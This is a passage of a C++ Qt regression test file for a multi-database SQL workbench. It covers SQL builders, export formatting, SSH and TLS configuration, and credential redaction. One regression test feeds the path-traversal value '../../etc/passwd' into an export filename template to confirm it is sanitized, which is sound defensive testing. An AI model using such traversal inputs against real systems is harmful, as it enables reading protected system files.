                 QStringLiteral("Nullable(String)"));
        QCOMPARE(quesail::unwrapClickHouseWrapperType(QStringLiteral("LowCardinality(Nullable(Int32))")),
                 QStringLiteral("Int32"));
        QCOMPARE(quesail::buildClickHouseUseDatabaseSql(QStringLiteral("metrics")),
                 QStringLiteral("USE `metrics`;"));
        const auto mtlsOk = quesail::validateClickHouseClientCertAuth(
            QStringLiteral("/certs/client.crt"), QStringLiteral("/certs/client.key"), QStringLiteral("/certs/ca.crt"));
        QVERIFY(mtlsOk.valid);
        QVERIFY(mtlsOk.mutualTlsEnabled);

        QVERIFY(quesail::isTdengineSupertableType(QStringLiteral("SUPER_TABLE")));
        QVERIFY(quesail::shouldSkipTdengineSupertableDirectDataExport(true));
        const QString tdInsert = quesail::buildTdengineSubtableInsertSql(
            QStringLiteral("iot"), QStringLiteral("meter_01"), QStringLiteral("meters"),
            {QStringLiteral("'shanghai'")}, {QStringLiteral("ts"), QStringLiteral("v")},
            {QStringLiteral("'2026-12-14 00:00:00'"), QStringLiteral("42.5")});
        QCOMPARE(tdInsert, QStringLiteral("INSERT INTO `iot`.`meter_01` USING `iot`.`meters` TAGS ('shanghai') (`ts`, `v`) VALUES ('2026-12-14 00:00:00', 42.5);"));

        const QString trig = quesail::wrapMysqlTriggerExportWithDelimiter(
            QStringLiteral("CREATE TRIGGER tr_audit AFTER INSERT ON t FOR EACH ROW BEGIN SET @x = 1; END;"),
            QStringLiteral("$$"));
        QVERIFY(trig.startsWith(QStringLiteral("DELIMITER $$\n")));
        QVERIFY(trig.endsWith(QStringLiteral("END$$\nDELIMITER ;")));
    }

    // BO5 & BO6 & BO7 & BO8: Grid JSON display, SQLite jsonb, comments strip, server filter, paste sanitize, numeric separators, process TSV
    {
        QCOMPARE(quesail::formatJsonCellForGridDisplay(QStringLiteral("[]"), false), QStringLiteral("[]"));
        QCOMPARE(quesail::formatJsonCellForGridDisplay(QVariantList{}, false), QStringLiteral("[]"));
        QCOMPARE(quesail::formatSqliteJsonbSqlLiteral(QStringLiteral("{\"msg\":\"it's \\\"ok\\\"\"}")),
                 QStringLiteral("jsonb('{\"msg\":\"it''s \\\"ok\\\"\"}')"));
        QCOMPARE(quesail::stripLeadingSqlCommentsForEditCheck(QStringLiteral("/* lead */\n-- c\nSELECT * FROM users")),
                 QStringLiteral("SELECT * FROM users"));
        QCOMPARE(quesail::buildSanitizedServerSideTableFilterWhere(QStringLiteral("status = 'ok'\n-- disabled = 1;")),
                 QStringLiteral("status = 'ok'"));

        const QString pasted = quesail::sanitizeClipboardTextForSqlEditorPaste(
            QStringLiteral("SELECT") + QChar(0x00A0) + QStringLiteral("1") + QChar(0x200B) + QStringLiteral(";\r\n"));
        QCOMPARE(pasted, QStringLiteral("SELECT 1;\n"));

        QCOMPARE(quesail::formatNumericCellWithSeparators(QStringLiteral("-1234567.89"), QLatin1Char('.'), QLatin1Char(',')),
                 QStringLiteral("-1,234,567.89"));

        const quesail::DbSessionInfo sess{QStringLiteral("101"), QStringLiteral("app"), QStringLiteral("10.0.0.5"),
                                          QStringLiteral("prod"), QStringLiteral("Query"), QStringLiteral("active"), 250,
                                          QString(), QString(), QStringLiteral("SELECT\n1")};
        const QString tsv = quesail::formatSessionsAsTsvForClipboard({sess}, true);
        QVERIFY(tsv.contains(QStringLiteral("101\tapp\t10.0.0.5\tprod\tactive\t250\tSELECT 1")));
    }

    // BO9 & BO10 & BO11: Redshift external cols, libSQL tables, SQLite ciphers, PG force drop, reconnect DB, PK+FK badge
    {
        QVERIFY(quesail::buildRedshiftExternalColumnsSql(QStringLiteral("spectrum"), QStringLiteral("events"))
                    .contains(QStringLiteral("svv_external_columns")));
        QVERIFY(quesail::buildLibSqlUserTablesCatalogSql().contains(QStringLiteral("NOT LIKE 'libsql_%'")));
        QCOMPARE(quesail::classifySqliteEncryptionCipherFamily(QStringLiteral("sqlcipher4")),
                 quesail::SqliteEncryptionCipherFamily::SqlCipherV4);

        QCOMPARE(quesail::buildPostgresForceDropDatabaseSql(QStringLiteral("staging"), 16),
                 QStringList({QStringLiteral("DROP DATABASE \"staging\" WITH (FORCE);")}));
        QCOMPARE(quesail::resolveDatabaseNameOnReconnect(QStringLiteral("MyMixedDb"), QStringLiteral("defaultdb")),
                 QStringLiteral("MyMixedDb"));
        QVERIFY(quesail::buildPostgresDatabasesCatalogSql(false, false).contains(QStringLiteral("datistemplate = false")));
        QCOMPARE(quesail::resolveColumnKeyBadgeRole(true, true, true), QStringLiteral("PK+FK"));
        QCOMPARE(quesail::resolveColumnKeyBadgeRole(true, false, false), QStringLiteral("PK"));
    }

    // BO12 & BO13 & BO14 & BO15: PEM bundle, dual-stack, Azure MySQL, SSH config/agent/backoff, Databricks/Cloud, LLM URL
    {
        QCOMPARE(quesail::recommendedAzureMysqlSslMode(QStringLiteral("db1.mysql.database.azure.com")),
                 QStringLiteral("verify-ca"));
        QVERIFY(quesail::formatConnectionTimeoutDiagnostic(QStringLiteral("db.internal"), 5432, 30)
                    .contains(QStringLiteral("db.internal:5432")));

        QVERIFY(quesail::shouldParsePrivateKeyForSshAuth(quesail::SshAuthentication::PublicKey));
        const QString sshCfg = QStringLiteral(
            "Host prod-*\n  HostName 10.20.0.10\n  User bastion\n  Port 2222\n  ProxyJump jump.corp\n");
        const auto m = quesail::resolveSshConfigForHostAlias(sshCfg, QStringLiteral("prod-pg"));
        QVERIFY(m.matched);
        QCOMPARE(m.hostName, QStringLiteral("10.20.0.10"));
        QCOMPARE(m.user, QStringLiteral("bastion"));
        QCOMPARE(m.port, 2222);
        QCOMPARE(m.proxyJump, QStringLiteral("jump.corp"));

        QCOMPARE(quesail::resolveEffectiveSshUsername(QString(), QStringLiteral("cfg_user"), QStringLiteral("os_user")),
                 QStringLiteral("cfg_user"));
        const auto b0 = quesail::computeSshTunnelReconnectPlan(0, 5, 1000);
        QVERIFY(b0.shouldRetry);
        QCOMPARE(b0.delayMs, 1000);

        const auto dbrOauth = quesail::validateDatabricksOAuthU2mConfig(
            QStringLiteral("adb-123.azuredatabricks.net"), QStringLiteral("/sql/1.0/warehouses/abc"));
        QVERIFY(dbrOauth.valid);
        QCOMPARE(dbrOauth.authorizationEndpoint, QStringLiteral("https://adb-123.azuredatabricks.net/oidc/v1/authorize"));
        QVERIFY(quesail::resolveCloudAuthPromptKind(true, false, false) == quesail::CloudAuthPromptKind::AwsProfileOrIam);

        const auto llm = quesail::parseFlexibleLlmHostUrl(QStringLiteral("localhost:11434"));
        QVERIFY(llm.valid);
        QVERIFY(llm.bypassSystemProxy);
        QCOMPARE(llm.resolvedUrl, QStringLiteral("http://localhost:11434/v1/models"));
    }

    // BO16 & BO17 & BO18: Filter+sort tables, fallback filter cols, pinned tab guard, copy with header / IN list
    {
        QCOMPARE(quesail::filterAndSortTableNames({QStringLiteral("user_roles"), QStringLiteral("audit_users"), QStringLiteral("orders")},
                                                  QStringLiteral("user"), true),
                 QStringList({QStringLiteral("audit_users"), QStringLiteral("user_roles")}));
        QCOMPARE(quesail::populateFilterColumnCandidates({}, {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("id")}),
                 QStringList({QStringLiteral("id"), QStringLiteral("name")}));

        QCOMPARE(quesail::ui::selectTargetResultTabIndexForNewQuery(1, {false, false, false}), 1);
        QCOMPARE(quesail::ui::formatGridCopyWithOptionalHeader({QStringLiteral("id"), QStringLiteral("name")},
                                                               {{QStringLiteral("1"), QStringLiteral("Alice")}}, true),
                 QStringLiteral("id\tname\n1\tAlice"));
        QCOMPARE(quesail::ui::formatColumnValuesForClipboard({QStringLiteral("a"), QStringLiteral("O'Reilly")}, true),
                 QStringLiteral("'a', 'O''Reilly'"));
    }
}

void WorkbenchRegressionTest::testSprintBOBugFixesAndRegressions() {
    // Regression BO1 & BO2 & BO3: No bare 0x JSON token; no Enum(50) ClickHouse CSV inference; half mTLS rejected; supertable skipped
    {
        const QString jsonBin = quesail::formatBinaryCellForJsonExport(QByteArray::fromHex("1234"), false);
        QCOMPARE(jsonBin, QStringLiteral("0x1234"));
        QCOMPARE(quesail::expandExportFilenameTemplate(QStringLiteral("${table}.sql"), QStringLiteral("../../etc/passwd")),
                 QStringLiteral("______etc_passwd.sql"));

        QVERIFY(!quesail::mapCsvInferredTypeToClickHouse(QStringLiteral("enum"), false).contains(QLatin1String("Enum"), Qt::CaseInsensitive));
        QVERIFY(!quesail::validateClickHouseClientCertAuth(QStringLiteral("/only/cert.pem"), QString()).valid);
        QVERIFY(quesail::shouldSkipTdengineSupertableDirectDataExport(true));
    }

    // Regression BO5 & BO11 & BO12: NULL vs []; MSSQL active tx DB switch blocked; PG <13 force drop terminates; multi-cert PEM & IPv4 order
    {
        QCOMPARE(quesail::formatJsonCellForGridDisplay(QVariant(), true), QStringLiteral("(NULL)"));
        QVERIFY(quesail::formatJsonCellForGridDisplay(QStringLiteral("[]"), false) != QStringLiteral("(NULL)"));
        QCOMPARE(quesail::buildSanitizedServerSideTableFilterWhere(QStringLiteral("-- only a comment\n# second comment")),
                 QString());

        QString txReason;
        QVERIFY(!quesail::canSwitchDatabaseInCurrentSession(quesail::DatabaseKind::SQLServer, true, &txReason));
        QVERIFY(!txReason.isEmpty());
        QCOMPARE(quesail::buildPostgresForceDropDatabaseSql(QStringLiteral("legacy_db"), 12).size(), 2);

        const QString bundlePem = QStringLiteral(
            "-----BEGIN CERTIFICATE-----\nAQID\n-----END CERTIFICATE-----\n"
            "-----BEGIN CERTIFICATE-----\nBAUG\n-----END CERTIFICATE-----\n");
        QCOMPARE(quesail::extractAllPemCertificatesDer(bundlePem).size(), 2);

        QCOMPARE(quesail::orderDualStackConnectAddresses({QStringLiteral("::1"), QStringLiteral("127.0.0.1"), QStringLiteral("::1")}, true),
                 QStringList({QStringLiteral("127.0.0.1"), QStringLiteral("::1")}));
    }

    // Regression BO13 & BO14 & BO15 & BO17 & BO18: SSH Agent skips key parse; backoff stops; HTTP Databricks rejected; RDS SSL hint; pinned tab safe; settings round-trip
    {
        QVERIFY(!quesail::shouldParsePrivateKeyForSshAuth(quesail::SshAuthentication::Agent));
        QVERIFY(!quesail::shouldParsePrivateKeyForSshAuth(quesail::SshAuthentication::Password));
        QVERIFY(!quesail::computeSshTunnelReconnectPlan(5, 5, 1000).shouldRetry);

        QVERIFY(!quesail::validateDatabricksOAuthU2mConfig(QStringLiteral("http://insecure.example.com"), QStringLiteral("/sql/1.0/a")).valid);
        const QString rdsHint = quesail::diagnoseAwsRdsPgHbaNoEncryptionError(
            QStringLiteral("FATAL: no pg_hba.conf entry for host \"1.2.3.4\", user \"u\", no encryption"),
            QStringLiteral("mydb.xyz.us-east-1.rds.amazonaws.com"));
        QVERIFY(rdsHint.contains(QStringLiteral("AWS RDS")));

        const auto ipv6Llm = quesail::parseFlexibleLlmHostUrl(QStringLiteral("[::1]:11434"));
        QVERIFY(ipv6Llm.valid);
        QVERIFY(ipv6Llm.bypassSystemProxy);

        QCOMPARE(quesail::ui::selectTargetResultTabIndexForNewQuery(0, {true, false}), -1);

        ApplicationSettings s;
        s.alwaysShowTabBar = false;
        s.quoteSnowflakeIdentifiers = true;
        s.tableDescriptionFontSize = 15;
        s.gridHeaderSortIconStyle = QStringLiteral("minimal");
        s.connectionListSortMode = QStringLiteral("name_asc");

        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings restored;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, restored, &err));
        QVERIFY(!restored.alwaysShowTabBar);
        QVERIFY(restored.quoteSnowflakeIdentifiers);
        QCOMPARE(restored.tableDescriptionFontSize, 15);
        QCOMPARE(restored.gridHeaderSortIconStyle, QStringLiteral("minimal"));
        QCOMPARE(restored.connectionListSortMode, QStringLiteral("name_asc"));
    }
}

void WorkbenchRegressionTest::testSprintBPFeatures() {
    // BP1 & BP2: Dialect SQL string escaping, mysqldump flags, pattern ext, XML/comma CSV, XLSX precision, PG unique/dump/order
    {
        QCOMPARE(quesail::escapeSqlStringLiteralForDialect(quesail::DatabaseKind::MySQL, QStringLiteral("a\\b'c")),
                 QStringLiteral("'a\\\\b''c'"));
        QCOMPARE(quesail::escapeSqlStringLiteralForDialect(quesail::DatabaseKind::PostgreSQL, QStringLiteral("a\\b'c")),
                 QStringLiteral("'a\\b''c'"));

        const QStringList mFlags = quesail::buildMysqlDumpOptionalFlags(false, true, false, true);
        QVERIFY(!mFlags.contains(QStringLiteral("--routines")));
        QVERIFY(mFlags.contains(QStringLiteral("--skip-comments")));
        QCOMPARE(quesail::preserveExportPatternExtension(QStringLiteral("prod_${date}.backup"), QStringLiteral("orders_${date}")),
                 QStringLiteral("orders_${date}.backup"));
        QCOMPARE(quesail::formatCsvCellPreservingXmlAndCommas(QStringLiteral("<tag k=\"1\">a,b</tag>")),
                 QStringLiteral("\"<tag k=\"\"1\"\">a,b</tag>\""));
        QVERIFY(quesail::formatExactDecimalCellForXlsx(QStringLiteral("123456789012345678.90")).storeAsTextToPreservePrecision);
        QVERIFY(!quesail::formatExactDecimalCellForXlsx(QStringLiteral("0.00123")).storeAsTextToPreservePrecision);

        QCOMPARE(quesail::buildPostgresUniqueConstraintDdl(QStringLiteral("public"), QStringLiteral("users"), QStringLiteral("uq_email"), {QStringLiteral("email")}),
                 QStringLiteral("ALTER TABLE ONLY \"public\".\"users\" ADD CONSTRAINT \"uq_email\" UNIQUE (\"email\");"));
        QVERIFY(quesail::buildPgDumpWholeDatabaseArgs(QStringLiteral("app"), QStringLiteral("c"), true).contains(QStringLiteral("-d")));
        QCOMPARE(quesail::buildDeterministicPagedExportOrderBy({QStringLiteral("tenant_id"), QStringLiteral("id")}),
                 QStringLiteral("ORDER BY \"tenant_id\", \"id\""));
    }

    // BP3 & BP4 & BP5: Savepoint rollback, transaction classification, read browse, safe mode, DML EXPLAIN & EXPLAIN WITH CTEs, PG serial & schema
    {
        QCOMPARE(quesail::buildRollbackToSavepointSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("sp1")),
                 QStringLiteral("ROLLBACK TO SAVEPOINT \"sp1\";"));
        QVERIFY(quesail::classifyTransactionControlStatement(QStringLiteral("/* c */ COMMIT;")) ==
                quesail::TransactionBoundaryAction::Commit);
        QVERIFY(quesail::classifyTransactionControlStatement(QStringLiteral("ROLLBACK TO SAVEPOINT sp1;")) ==
                quesail::TransactionBoundaryAction::RollbackToSavepoint);
        QVERIFY(quesail::shouldUseAutoCommitForReadOnlyTableBrowse(true, true));
        QVERIFY(!quesail::requiresSafeModeUnlockForStatement(QStringLiteral("-- read\nSELECT 1")));

        QVERIFY(quesail::statementSupportsExecutionPlan(quesail::DatabaseKind::MySQL, QStringLiteral("UPDATE t SET x=1")));
        QCOMPARE(quesail::extractTopLevelCteNamesFromExplainOrQuery(
                     QStringLiteral("EXPLAIN ANALYZE WITH a AS (SELECT 1), b(col) AS MATERIALIZED (SELECT 2) SELECT * FROM a JOIN b")),
                 QStringList({QStringLiteral("a"), QStringLiteral("b")}));

        QCOMPARE(quesail::normalizePostgresSerialEquivalentType(QStringLiteral("bigint"), QStringLiteral("nextval('seq'::regclass)")),
                 QStringLiteral("serial8"));
        QCOMPARE(quesail::buildPostgresSchemaEnsureAndOwnerDdl(QStringLiteral("reporting"), QStringLiteral("bi_owner")).size(), 2);
    }

    // BP6 & BP7 & BP8: Oracle trigger qual, cross-DB FK, MSSQL trigger drop, Oracle partition, Doris/GBase, FK WHERE, enum[], precision, UUID, insertable cols, 1:1 & SVG XML
    {
        QCOMPARE(quesail::normalizeOracleTriggerQualifiedName(QStringLiteral("HR"), QStringLiteral("\"HR\".\"TR_EMP\"")),
                 QStringLiteral("\"HR\".\"TR_EMP\""));
        QCOMPARE(quesail::formatCrossDatabaseForeignKeyTarget(quesail::DatabaseKind::MySQL, QStringLiteral("auth"), QString(), QStringLiteral("users")),
                 QStringLiteral("`auth`.`users`"));
        QCOMPARE(quesail::buildSqlServerDropTriggerSql(QStringLiteral("dbo"), QStringLiteral("tr_u"), false),
                 QStringLiteral("DROP TRIGGER IF EXISTS [dbo].[tr_u];"));
        QVERIFY(quesail::buildOracleRangePartitionClause(QStringLiteral("created_at"), {{QStringLiteral("p2026"), QStringLiteral("DATE '2027-01-01'")}})
                    .contains(QStringLiteral("PARTITION BY RANGE")));
        QVERIFY(quesail::buildDorisCreateIndexSql(QStringLiteral("analytics"), QStringLiteral("logs"), QStringLiteral("idx_msg"), {QStringLiteral("msg")}, QStringLiteral("INVERTED"))
                    .contains(QStringLiteral("USING INVERTED")));
        QCOMPARE(quesail::buildInformixOrGbaseCommentSql(QStringLiteral("orders"), QStringLiteral("amount"), QStringLiteral("total")),
                 QStringLiteral("COMMENT ON COLUMN \"orders\".\"amount\" IS 'total';"));

        QCOMPARE(quesail::buildCompositeFkLookupWhereSql(quesail::DatabaseKind::MySQL, {QStringLiteral("org_id"), QStringLiteral("user_id")}, {QStringLiteral("10"), QStringLiteral("'u1'")}),
                 QStringLiteral("`org_id` = 10 AND `user_id` = 'u1'"));
        QCOMPARE(quesail::formatPostgresEnumArrayLiteral({QStringLiteral("open"), QStringLiteral("closed")}, QStringLiteral("public.ticket_state")),
                 QStringLiteral("ARRAY['open', 'closed']::\"public\".\"ticket_state\"[]"));
        QCOMPARE(quesail::preserveSmallDecimalPrecisionText(QStringLiteral("0.00000012")), QStringLiteral("0.00000012"));
        QCOMPARE(quesail::formatUuidFilterLiteralForDialect(quesail::DatabaseKind::PostgreSQL, QStringLiteral("550E8400-E29B-41D4-A716-446655440000")),
                 QStringLiteral("'550e8400-e29b-41d4-a716-446655440000'::uuid"));

        quesail::TableColumn cId; cId.name = QStringLiteral("id"); cId.primaryKey = 1; cId.autoIncrement = true;
        quesail::TableColumn cName; cName.name = QStringLiteral("name");
        QCOMPARE(quesail::filterInsertableNonGeneratedColumns({cId, cName}), QStringList({QStringLiteral("name")}));

        quesail::TableDefinition td;
        td.columns = {cId, cName};
        quesail::TableObject fk; fk.kind = quesail::TableObjectKind::ForeignKey; fk.columns = {QStringLiteral("id")};
        QVERIFY(quesail::er::isOneToOneForeignKeyRelationship(td, fk));
        QCOMPARE(quesail::er::sanitizeErSvgExportXmlText(QStringLiteral("A & B <C>") + QChar(0x0007)),
                 QStringLiteral("A &amp; B &lt;C&gt;"));
    }

    // BP9 & BP10 & BP11: Oracle '/' blocks + seq, Timescale size/timestamp, DuckDB nested/hex/copy/tz/disconnect
    {
        const QString oraScript = QStringLiteral("BEGIN\n  NULL;\nEND;\n/\nSELECT 1 FROM DUAL;\n");
        const QStringList stmts = quesail::splitOracleScriptPreservingSlashBlocks(oraScript);
        QCOMPARE(stmts.size(), 2);
        QCOMPARE(stmts.at(1), QStringLiteral("SELECT 1 FROM DUAL"));
        QVERIFY(quesail::buildOracleCreateSequenceDdl(QStringLiteral("APP"), QStringLiteral("SEQ_ID"), 1, 1, 100, 0, false)
                    .contains(QStringLiteral("NOCACHE NOCYCLE;")));

        QVERIFY(quesail::buildTimescaleHypertableSizeSql(QStringLiteral("telemetry"), QStringLiteral("cpu"))
                    .contains(QStringLiteral("hypertable_detailed_size")));
        QCOMPARE(quesail::normalizeTimescaleTimestampValue(qint64(1700000000)), QStringLiteral("2023-11-14T22:13:20.000Z"));

        QVERIFY(quesail::isDuckDbNestedDisplayType(QStringLiteral("STRUCT(a INT, b VARCHAR)")));
        QCOMPARE(quesail::buildDuckDbBlobHexProjectionExpr(QStringLiteral("payload"), QStringLiteral("BLOB")),
                 QStringLiteral("hex(\"payload\")"));
        QCOMPARE(quesail::buildDuckDbBulkCopyFromSql(QStringLiteral("events"), QStringLiteral("/data/events.parquet")),
                 QStringLiteral("COPY \"events\" FROM '/data/events.parquet' (FORMAT PARQUET);"));
        QCOMPARE(quesail::formatDuckDbTimestamptzWithUtcOffset(QStringLiteral("2026-12-14 10:00:00")),
                 QStringLiteral("2026-12-14 10:00:00+00:00"));
        QVERIFY(quesail::shouldCloseDuckDbHandleOnDisconnect(QStringLiteral("/tmp/analytics.duckdb")));
    }

    // BP12 & BP13 & BP14: Engine helpers, Redis/Mongo limits & CLI URI, OceanBase tenant, SM3, Okta, Cassandra, PG UTF8, SQLite lock
    {
        QVERIFY(quesail::isProxySqlHostgroupLockError(QStringLiteral("ERROR 9006: connection is locked to hostgroup 0")));
        QCOMPARE(quesail::buildPostgresSafePreviewCastExpr(QStringLiteral("\"doc\""), QStringLiteral("xml"), 200),
                 QStringLiteral("left((\"doc\")::text, 200)"));
        QCOMPARE(quesail::kingbaseFallbackDefaultDatabases(QStringLiteral("app")).mid(0, 2),
                 QStringList({QStringLiteral("app"), QStringLiteral("test")}));
        QCOMPARE(quesail::buildStarRocksDropViewOrMViewSql(QStringLiteral("bi"), QStringLiteral("mv_sales"), true),
                 QStringLiteral("DROP MATERIALIZED VIEW IF EXISTS `bi`.`mv_sales`;"));
        QVERIFY(quesail::starRocksTableSupportsRowUpdate(QStringLiteral("PRIMARY_KEYS")));
        QCOMPARE(quesail::quoteDamengObjectPreservingCase(QStringLiteral("sales"), QStringLiteral("order_items")),
                 QStringLiteral("\"sales\".\"order_items\""));
        QCOMPARE(quesail::appendSqlServerTableHint(QStringLiteral("[dbo].[orders]"), QStringLiteral("nolock")),
                 QStringLiteral("[dbo].[orders] WITH (NOLOCK)"));
        QVERIFY(!quesail::canApplyClickHouseSessionSetting(true, QStringLiteral("output_format_binary_write_json_as_string")));

        QCOMPARE(quesail::clampRedisScanMaxKeysLimit(50), 100);
        QVERIFY(!quesail::shouldSendRedisSelectDbCommand(1, true));
        QCOMPARE(quesail::computeBoundedMongoSchemaSampleSize(500000, 100), 100);
        QCOMPARE(quesail::formatMongoDocumentAsInsertOneSql(QStringLiteral("orders"), QStringLiteral("{\"a\":1}")),
                 QStringLiteral("db.getCollection(\"orders\").insertOne({\"a\":1});"));
        const auto uri = quesail::parseCliNoSqlConnectionUri(QStringLiteral("mongodb://u:p@mongo.internal:27018/shop?authSource=admin"));
        QVERIFY(uri.valid);
        QCOMPARE(uri.database, QStringLiteral("shop"));
        QVERIFY(!uri.sanitizedDisplayUri.contains(QStringLiteral("u:p@")));

        QCOMPARE(quesail::formatOceanBaseUserWithTenant(QStringLiteral("root"), QStringLiteral("mysql"), QStringLiteral("ob1")),
                 QStringLiteral("root@mysql#ob1"));
        QVERIFY(quesail::requiresGaussDbSm3AuthDriver(QStringLiteral("authentication type 13 (sm3) not supported")));
        QVERIFY(quesail::isValidSnowflakeOktaAuthenticatorUrl(QStringLiteral("https://corp.okta.com")));
        const auto cass = quesail::normalizeCassandraSocketOptions({10, 999999, true, true});
        QCOMPARE(cass.connectTimeoutMs, 500);
        QCOMPARE(cass.readTimeoutMs, 120000);
        QCOMPARE(quesail::buildPostgresUtf8ClientEncodingSql(), QStringLiteral("SET client_encoding TO 'UTF8';"));
    }

    // BP15 & BP16 & BP17 & BP18: Alt+Up SQL nav, non-recursive snippet placeholders, monitor SQLs, tabs/grid nav, elide, settings
    {
        const QString sql = QStringLiteral("SELECT 1;\n\n-- blank above comment\nSELECT 2;");
        QCOMPARE(quesail::findPreviousSqlStatementOffset(sql, sql.size()), 0);
        QCOMPARE(quesail::replaceSnippetPlaceholdersSafely(
                     QStringLiteral("SELECT ${a}, ${b}"),
                     {{QStringLiteral("a"), QStringLiteral("${b}")}, {QStringLiteral("b"), QStringLiteral("2")}}),
                 QStringLiteral("SELECT ${b}, 2"));
        QVERIFY(quesail::buildOracleLocksAndSessionsCatalogSql().contains(QStringLiteral("V$LOCKED_OBJECT")));
        QCOMPARE(quesail::extractPostgresRaiseNoticeMessages({QStringLiteral("NOTICE: hello"), QStringLiteral("ok")}),
                 QStringList({QStringLiteral("NOTICE: hello")}));
        QVERIFY(quesail::buildFirebirdTriggersCatalogSql(false).contains(QStringLiteral("RDB$TRIGGERS")));

        QVERIFY(quesail::ui::shouldOpenSeparateResultTabsForMultiQuery(3, true));
        QCOMPARE(quesail::ui::pushClosedTabHistory({}, {QStringLiteral("Q1"), QStringLiteral("SELECT 1"), QString(), QString()}).size(), 1);
        const auto navBack = quesail::ui::navigateDataEditorHistory({{QStringLiteral("a=1"), QStringLiteral("b=2")}, 1}, -1);
        QCOMPARE(navBack.currentIndex, 0);
        QCOMPARE(quesail::ui::elideExportTableNameMiddle(QStringLiteral("very_long_table_name_in_schema"), 16).size(), 16);
    }
}

void WorkbenchRegressionTest::testSprintBPBugFixesAndRegressions() {
    // Regression BP1 & BP3 & BP4: ANSI SQL preserves backslashes; FULL ROLLBACK vs SAVEPOINT; DML read-only check; EXPLAIN CTE skips nested parens
    {
        QCOMPARE(quesail::escapeSqlStringLiteralForDialect(quesail::DatabaseKind::PostgreSQL, QStringLiteral("C:\\temp\\a")),
                 QStringLiteral("'C:\\temp\\a'"));
        QVERIFY(quesail::classifyTransactionControlStatement(QStringLiteral("ROLLBACK TRANSACTION sp_one;")) ==
                quesail::TransactionBoundaryAction::RollbackToSavepoint);
        QVERIFY(quesail::classifyTransactionControlStatement(QStringLiteral("/* note */ ROLLBACK;")) ==
                quesail::TransactionBoundaryAction::Rollback);
        QVERIFY(quesail::requiresSafeModeUnlockForStatement(QStringLiteral("WITH d AS (SELECT 1) DELETE FROM t")));

        QCOMPARE(quesail::extractTopLevelCteNamesFromExplainOrQuery(
                     QStringLiteral("WITH c1 AS (SELECT (1 + 2)), c2 AS (SELECT '(x)' FROM t) SELECT * FROM c2")),
                 QStringList({QStringLiteral("c1"), QStringLiteral("c2")}));
    }

    // Regression BP6 & BP7 & BP8 & BP9 & BP11: No double Oracle schema; invalid UUID rejected; autoInc excluded; non-unique FK not 1:1; :memory: DuckDB stays open
    {
        QCOMPARE(quesail::normalizeOracleTriggerQualifiedName(QStringLiteral("APP"), QStringLiteral("APP.TR_TEST")),
                 QStringLiteral("APP.TR_TEST"));
        QCOMPARE(quesail::formatUuidFilterLiteralForDialect(quesail::DatabaseKind::PostgreSQL, QStringLiteral("not-a-uuid")),
                 QString());

        quesail::TableColumn cPk; cPk.name = QStringLiteral("id"); cPk.primaryKey = 1;
        quesail::TableColumn cFkCol; cFkCol.name = QStringLiteral("other_id");
        quesail::TableDefinition td; td.columns = {cPk, cFkCol};
        quesail::TableObject fk; fk.kind = quesail::TableObjectKind::ForeignKey; fk.columns = {QStringLiteral("other_id")};
        QVERIFY(!quesail::er::isOneToOneForeignKeyRelationship(td, fk));

        QVERIFY(!quesail::shouldCloseDuckDbHandleOnDisconnect(QStringLiteral(":memory:")));
        QCOMPARE(quesail::formatDuckDbTimestamptzWithUtcOffset(QStringLiteral("2026-12-14 10:00:00+08:00")),
                 QStringLiteral("2026-12-14 10:00:00+08:00"));
    }

    // Regression BP12 & BP13 & BP14 & BP15 & BP18: Drop MView vs View; Okta rejects http; SQLite lock message; settings round-trip
    {
        QCOMPARE(quesail::buildStarRocksDropViewOrMViewSql(QStringLiteral("db"), QStringLiteral("v1"), false),
                 QStringLiteral("DROP VIEW IF EXISTS `db`.`v1`;"));
        QVERIFY(!quesail::isValidSnowflakeOktaAuthenticatorUrl(QStringLiteral("http://corp.okta.com")));
        QVERIFY(!quesail::diagnoseSqliteDatabaseLockedError(QStringLiteral("SQLITE_BUSY: database is locked"), QStringLiteral("app.db")).isEmpty());
        QCOMPARE(quesail::normalizeQueryHistoryRetentionPolicy({5, 99999, false, true}).maxEntries, 50);

        ApplicationSettings s;
        s.openMultiQueryResultsInSeparateTabs = false;
        s.autoCommitReadOnlyTableBrowse = false;
        s.queryHistoryRetentionDays = 180;
        s.commentEditorVisibleLines = 10;

        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings restored;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, restored, &err));
        QVERIFY(!restored.openMultiQueryResultsInSeparateTabs);
        QVERIFY(!restored.autoCommitReadOnlyTableBrowse);
        QCOMPARE(restored.queryHistoryRetentionDays, 180);
        QCOMPARE(restored.commentEditorVisibleLines, 10);
    }
}

void WorkbenchRegressionTest::testSprintBQFeatures() {
    // BQ1 & BQ2 & BQ3: Roles/privileges/passwords, MySQL expired reset/plugins, MCP per-connection, CLI redaction, key mode, UNC
    {
        QVERIFY(quesail::buildPgDefaultPrivilegesCatalogSql(QStringLiteral("public")).contains(QStringLiteral("pg_default_acl")));
        QCOMPARE(quesail::includePostgresPublicMetaRole({QStringLiteral("reader")}),
                 QStringList({QStringLiteral("reader"), QStringLiteral("PUBLIC")}));
        QCOMPARE(quesail::formatPostgresPolicyRolesDisplay({QStringLiteral("app_ro"), QStringLiteral("app_rw")}),
                 QStringLiteral("app_ro, app_rw"));
        QVERIFY(quesail::shouldShowPostgresRoleMembersTab(true));
        QVERIFY(quesail::buildOracleTablePrivilegesCatalogSql(QStringLiteral("APP"), QStringLiteral("ORDERS"), true)
                    .contains(QStringLiteral("ALL_TAB_PRIVS")));
        QCOMPARE(quesail::buildMariaDbCreateRoleSql(QStringLiteral("auditor"), QStringLiteral("sec_admin")),
                 QStringLiteral("CREATE ROLE IF NOT EXISTS 'auditor' WITH ADMIN 'sec_admin';"));
        QVERIFY(quesail::isForcedPasswordChangeLoginError(quesail::DatabaseKind::MySQL, QStringLiteral("ERROR 1820: You must reset your password")));

        QCOMPARE(quesail::buildMysqlExpiredPasswordResetSql(quesail::DatabaseKind::MySQL, QStringLiteral("u"), QStringLiteral("%"), true),
                 QStringLiteral("ALTER USER USER() IDENTIFIED BY ?;"));
        QCOMPARE(quesail::buildMysqlCreateUserWithAuthPluginSql(QStringLiteral("app"), QStringLiteral("localhost"), QStringLiteral("mysql_native_password")),
                 QStringLiteral("CREATE USER IF NOT EXISTS 'app'@'localhost' IDENTIFIED WITH mysql_native_password BY ?;"));
